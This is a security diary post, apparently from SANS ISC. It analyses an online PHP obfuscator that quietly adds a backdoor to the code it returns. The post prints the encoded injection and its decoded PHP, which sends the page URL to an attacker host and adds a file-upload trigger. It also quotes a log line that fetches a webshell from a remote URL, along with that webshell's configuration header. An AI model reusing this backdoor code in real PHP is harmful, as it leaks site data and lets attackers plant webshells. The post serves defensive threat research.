---
ai_commentary: []
ai_commentary_meta:
  content_digest: ''
  generated_at: ''
  model: ''
  prompt_version: ''
  provider: ''
category: ai-security
date: '2026-12-14T00:16:07.323382+00:00'
exported_at: '2026-12-14T00:16:08.835229+00:00'
feed: https://isc.sans.edu/rssfeed.xml
language: en
source_url: https://isc.sans.edu/diary/rss/33556
structured_data:
  about: []
  author: ''
  description: 'Backdoored PHP Obfuscator, Author: Johannes Ullrich'
  headline: Backdoored PHP Obfuscator, (Sun, Nov 29th)
  inLanguage: en
  keywords: []
  main_image: ''
  original_source: https://isc.sans.edu/diary/rss/33556
  publisher:
    logo: /favicon.ico
    name: GTCode
title: Backdoored PHP Obfuscator, (Sun, Nov 29th)
updated_at: '2026-12-14T00:16:07.323382+00:00'
url_hash: 29b054e24c462f4555e9e2fc464a179341b61300
---

There are many reasons why someone would obfuscate backdoors. Few of them are "good". Many websites offer easy-to-use web-based tools to obfuscate PHP code. One of our readers,
Patrick Scholing from
[DNSBunker.org](https://dnsbunker.org/)
, spotted an interesting one that does a bit more than simply obfuscate code: obfuscator[.]tools.

This website hides some extra goodies in the obfuscated code. Being obfuscated, the introduced backdoor may, of course, go unnoticed. Let's start out with a very simple PHP snippet:

&gt; `&lt;?php
&gt;
&gt; echo('x');
&gt;
&gt; ?&gt;`

The result, selecting the "Legacy STT" method:

&gt; `&lt;?php
&gt;
&gt; $stt1 = "bVJh\x619swEP3uX3ErB\x74m\x51NGUdhaZ4X4aXDLK1c5wy\x4BEEo8mU2tSNPknHcsv8+SX\x62SpMxfhO/evffuSf7zdddCBBu\x6D8OYTzZCLDAPC5skVn3+/WXS3L+x\x58mbPZc5PNbtvFx\x30x\x73rn9\x63LdooIuG\x645/NGmmmSa\x311PJxMCl+DTZZw8xskTmafpA53f\x4C1OyPqsn8c9V\x76\x45zpK\x76lG1oYjY5oZ\x45i\x59l\x36wKyLUqkjSwJRJ/B8lsZU\x65\x74C7NQR5YH5n\x4BqDnRRdo0Kdi\x34yA\x37ZEH62D01syRZSiH\x35hex\x307jT\x5993VOAVW12XBmdWa7Mdt2463QlZj4wZ3NpjslIf\x33o86AdUI3TVFm9E+DsgvcUmGPNoeLyuL32uygtERW0aFAufnTGByWt\x46iJqikt1\x4BXxGzUd\x31FTg2xsbwZaVCkdwYDVDXrGFAAq\x6CUAc+ncXpE6nkC\x31mH\x45Hqvl\x72IS\x47ley7O1HMGCsgruGHjAEAv/X\x50pJYk0\x4Dmh4njI+rrwTnhwaAjrZsTUuvyss5rMnr3Ct8JhGEIry5Q5LmAi6+GCaYwTMOy\x34R\x79Vgg8\x58d95fQJPOGTqWUkjb8nBf\x61He\x61\x65kD25\x68n/Aw=\x3D";
&gt;
&gt; $stt0 = "sj1KbyNATMw=qcboXW+EAmqOEY7TduGUPAWrW/P4+BnD2QqIFfE/AOhEK75scrCKnfkpkB+M63iCbS0NHAvHwn86Xq4f9H187ijnEiIUEP8ubbr4AMjcqcWxuRfsuLtRLPHg1cRu6+HCAe/mFuPkcENkvyNKQKS/=S7YIZWMPia58c16Dy/uN+nm3QGNh9EmeGTHohMmx5";
&gt;
&gt; eval(gzinflate(base64_decode($stt1)));
&gt;
&gt; ?&gt;`

The result is quite a bit longer than what we started out with. But it is not unusual for obfuscation to increase the code size. The obfuscation method selected is a simple base64/gzip combination. For simple deobfuscation, I just replaced the "eval" with "print" and got:

&gt; `$k3yw = base64_decode('aHR0cHM6Ly9zaXlhaGkudG9wL2dob3N0Lw==');
&gt;
&gt; $cur = 'http://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
&gt;
&gt; $data = array('file_url' =&gt; $cur);
&gt;
&gt; $options = array(
&gt;
&gt; 'http' =&gt; array(
&gt;
&gt; 'method'  =&gt; 'POST',
&gt;
&gt; 'header'  =&gt; 'Content-type: application/x-www-form-urlencoded',
&gt;
&gt; 'content' =&gt; http_build_query($data),
&gt;
&gt; ),
&gt;
&gt; );
&gt;
&gt; $context = stream_context_create($options);
&gt;
&gt; $result = file_get_contents($k3yw, false, $context);`
&gt;
&gt; `if ( isset($_GET['mrz']) )
&gt;
&gt; {
&gt;
&gt; $remoteUrl      = $_GET['file'];
&gt;
&gt; $remoteContent  = file_get_contents($remoteUrl);
&gt;
&gt; $encodedContent = base64_encode($remoteContent);`
&gt;
&gt; `if (file_put_contents('mrz.php', base64_decode($encodedContent))) {
&gt;
&gt; echo "File : mrz.php Success !";
&gt;
&gt; } else {
&gt;
&gt; echo "Error";
&gt;
&gt; }
&gt;
&gt; exit;
&gt;
&gt; }
&gt;
&gt; echo('x');`

Note that my original code remains at the end as the last line. The code will appear to work "just fine". But a few extra lines have been added.

These extra lines will:

\* send the full URL of the page to https://siyahi.top/ghost/

\* introduce a simple arbitrary file upload feature that is triggered by the "mrz" URL parameter.

The uploaded file will be saved as "mrz.php". I send a request to the attacker's collection script attempting to "seed" it with a specific URL and will update this post if I see a request coming in for it. So far (about an hour later), I did not see a request for the specific URL.

The website used for command and control, siyahi.top, appears to be a compromised construction company website. But the "default" mailing address and the website's overall boilerplate look and feel may indicate that this is just a decoy to make the malicious site appear harmless during cursory inspection.

As usual: Be careful :)

Quick update:

It took a while, but the upload request came:

&gt; `[30/Nov/2026:05:03:25 +0000] "GET /usercounter.php?mrz&amp;file=http[s:]//betelgoldap[.]pl/wp-content/themes/faith-theme/languages/LEVIATHAN/haxorcgiapi/sitemap.php HTTP/1.1" 200 3 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36" 0.000`

The file uploaded to the server, 'sitemap.php', was an older PHP webshell:

&gt; `/*
&gt;
&gt; Author:         Solevisible/Alfa-Team
&gt;
&gt; Telegram:       https://telegram.me/solevisible
&gt;
&gt; YouTube:        https://youtube.com/solevisible
&gt;
&gt; Gmail:
&gt; [email protected]
&gt;
&gt; Date:           Monday, September 14, 2020
&gt;
&gt; */
&gt;
&gt; $GLOBALS['oZgNypoPRU'] = array(
&gt;
&gt; 'username' =&gt; 'alfa',
&gt;
&gt; 'password' =&gt; '-- md5 string removed --'
&gt;
&gt; 'safe_mode' =&gt; '0',
&gt;
&gt; 'login_page' =&gt; '403',
&gt;
&gt; 'show_icons' =&gt; '1',
&gt;
&gt; 'post_encryption' =&gt; false,
&gt;
&gt; 'cgi_api' =&gt; true,
&gt;
&gt; );`

Oddly enough, there has been no attempt to access the webshell, giving me some time to set up a decoy. The upload request came from 54.38.58.236, a known VPN endpoint.

--

Johannes B. Ullrich, Ph.D. , Dean of Research,
[SANS.edu](https://sans.edu)

[Twitter](https://jbu.me/164)
|
![](https://isc.sans.edu/diaryimages/images/Screenshot%202026-11-29%20at%203_53_48%E2%80%AFPM.png)